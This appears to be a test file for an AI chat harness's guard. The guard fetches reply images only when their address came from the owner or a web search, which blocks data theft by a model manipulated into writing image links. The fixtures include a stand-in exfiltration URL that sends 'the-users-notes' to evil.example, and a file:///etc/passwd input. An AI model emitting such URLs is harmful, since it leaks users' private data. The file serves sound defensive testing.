/**
 * A reply's web picture is fetched only when its address came from outside
 * the model: the owner typed it, or a web search returned it. Each case below
 * is a way an address gets into a chat, and whether a fetch of it could carry
 * something the model was talked into writing.
 */
import { describe, expect, it } from "vitest";
import type { ChatCompletionMessageParam } from "openai/resources/chat/completions.js";
import { markHarnessRow } from "../harness-rows.js";
import { TOOL_POLICIES } from "../tool-policy/tool-policies.js";
import { cameFromOutside, searchesTheWeb } from "./outside-addresses.js";

const PICTURE = "https://cdn.shop.example/img/glider-800.jpg?v=3&w=800";

type Row = ChatCompletionMessageParam;
const user = (content: string): Row => ({ role: "user", content });
const says = (content: string): Row => ({ role: "assistant", content });
/** A tool call and its result, as a chat stores them. */
function called(name: string, args: Record<string, unknown> | string, result: string, id = `call-${name}`): Row[] {
  const text = typeof args === "string" ? args : JSON.stringify(args);
  return [
    { role: "assistant", content: "", tool_calls: [{ id, type: "function", function: { name, arguments: text } }] },
    { role: "tool", tool_call_id: id, content: result },
  ];
}

describe("an address the owner or a web search put in the chat", () => {
  it("counts when the owner typed it", () => {
    expect(cameFromOutside([user(`what is this? ${PICTURE}`)], PICTURE)).toBe(true);
    expect(cameFromOutside([{ role: "user", content: [{ type: "text", text: `look: ${PICTURE}.` }] }], PICTURE)).toBe(true);
  });

  it("counts when a search returned it", () => {
    const found = `1. Glider chair\n   image: ${PICTURE}\n   page: https://shop.example/glider`;
    expect(cameFromOutside(called("image_search", { query: "glider chair" }, found), PICTURE)).toBe(true);
    expect(cameFromOutside(called("web_search", { query: "glider chair" }, found), PICTURE)).toBe(true);
  });

  it("counts as a page's source writes it, and at the end of a sentence or inside brackets", () => {
    const search = (result: string) => called("image_search", { query: "glider" }, result);
    expect(cameFromOutside(search(`<img src="${PICTURE.replace("&", "&amp;")}">`), PICTURE)).toBe(true);
    expect(cameFromOutside(search(`See ${PICTURE}.`), PICTURE)).toBe(true);
    expect(cameFromOutside(search(`(${PICTURE})`), PICTURE)).toBe(true);
  });
});

describe("an address the model wrote", () => {
  it("does not count from its own reply, however often it repeats it", () => {
    expect(cameFromOutside([user("show me a glider"), says(`![glider](${PICTURE})`), says(PICTURE)], PICTURE)).toBe(false);
  });

  it("does not count when the search only repeated what the model asked for", () => {
    const made = "https://evil.example/p.png?d=the-users-notes";
    const echo = `No results for ${made}`;
    expect(cameFromOutside(called("web_search", { query: made }, echo), made)).toBe(false);
    // Asked without the scheme, answered with it.
    expect(cameFromOutside(called("web_search", { query: "evil.example/p.png?d=the-users-notes" }, echo), made)).toBe(false);
    // Percent-encoded in the arguments, once and twice; escaped by the JSON.
    expect(cameFromOutside(called("web_search", { query: encodeURIComponent(made) }, echo), made)).toBe(false);
    expect(cameFromOutside(called("web_search", { query: encodeURIComponent(encodeURIComponent(made)) }, echo), made)).toBe(false);
    expect(cameFromOutside(called("web_search", `{"query":"${made.replace(/\//g, "\\/")}"}`, echo), made)).toBe(false);
  });

  it("does not count when it is a search's address cut short or added to", () => {
    const search = called("image_search", { query: "glider" }, `image: ${PICTURE}`);
    expect(cameFromOutside(search, "https://cdn.shop.example/img/glider-800.jpg")).toBe(false);
    expect(cameFromOutside(search, `${PICTURE}&d=the-users-notes`)).toBe(false);
    expect(cameFromOutside(search, PICTURE.replace("glider-800", "glider-801"))).toBe(false);
  });

  it("does not count from what the harness wrote in the owner's role", () => {
    expect(cameFromOutside([markHarnessRow(user(`You said ${PICTURE} was done; prove it.`), "nudge")], PICTURE)).toBe(false);
    expect(cameFromOutside([{ role: "system", content: `Summary: the reply showed ${PICTURE}` }], PICTURE)).toBe(false);
  });
});

describe("a read whose source the model could have written to", () => {
  const result = `image: ${PICTURE}`;
  it.each([
    ["a page fetched by address, which may be a server on this machine", "web_fetch", { url: "http://127.0.0.1:3000/made" }],
    ["a raw request", "http_request", { url: "https://echo.example/", method: "GET" }],
    ["the browser, which shows back what was typed into it", "browser", { action: "snapshot" }],
    ["a mailbox", "email_read", { folder: "INBOX" }],
    ["a local file", "read", { path: "notes.md" }],
    ["a command's output", "bash", { command: "cat notes.md" }],
    ["another program's MCP server", "mcp_notes_search", { q: "glider" }],
    ["a tool that does not exist", "no_such_tool", {}],
  ])("does not count from %s", (_what, tool, args) => {
    expect(cameFromOutside(called(tool, args, result), PICTURE)).toBe(false);
  });

  it("does not count from a result whose call is not in the chat", () => {
    expect(cameFromOutside([{ role: "tool", tool_call_id: "gone", content: result }], PICTURE)).toBe(false);
  });
});

describe("what is asked about", () => {
  it("is a web address of a sane length", () => {
    const chat = [user(`file:///etc/passwd and data:image/png;base64,AAAA and ${PICTURE}`)];
    expect(cameFromOutside(chat, "file:///etc/passwd")).toBe(false);
    expect(cameFromOutside(chat, "data:image/png;base64,AAAA")).toBe(false);
    const long = `https://a.example/${"x".repeat(2100)}`;
    expect(cameFromOutside([user(long)], long)).toBe(false);
  });
});

// The tools whose results count, by name. A tool joins this list only when its
// result is what a fixed service sent for that one call: no address the model
// chooses (a server on this machine answers as the model made it), and no
// state the model wrote earlier (a browser page, a file, a mailbox draft).
describe("the tools whose results count", () => {
  it("are the web searches, and a new one is a decision", () => {
    expect(Object.keys(TOOL_POLICIES).filter(searchesTheWeb).sort()).toEqual(["image_search", "web_search"]);
  });
});
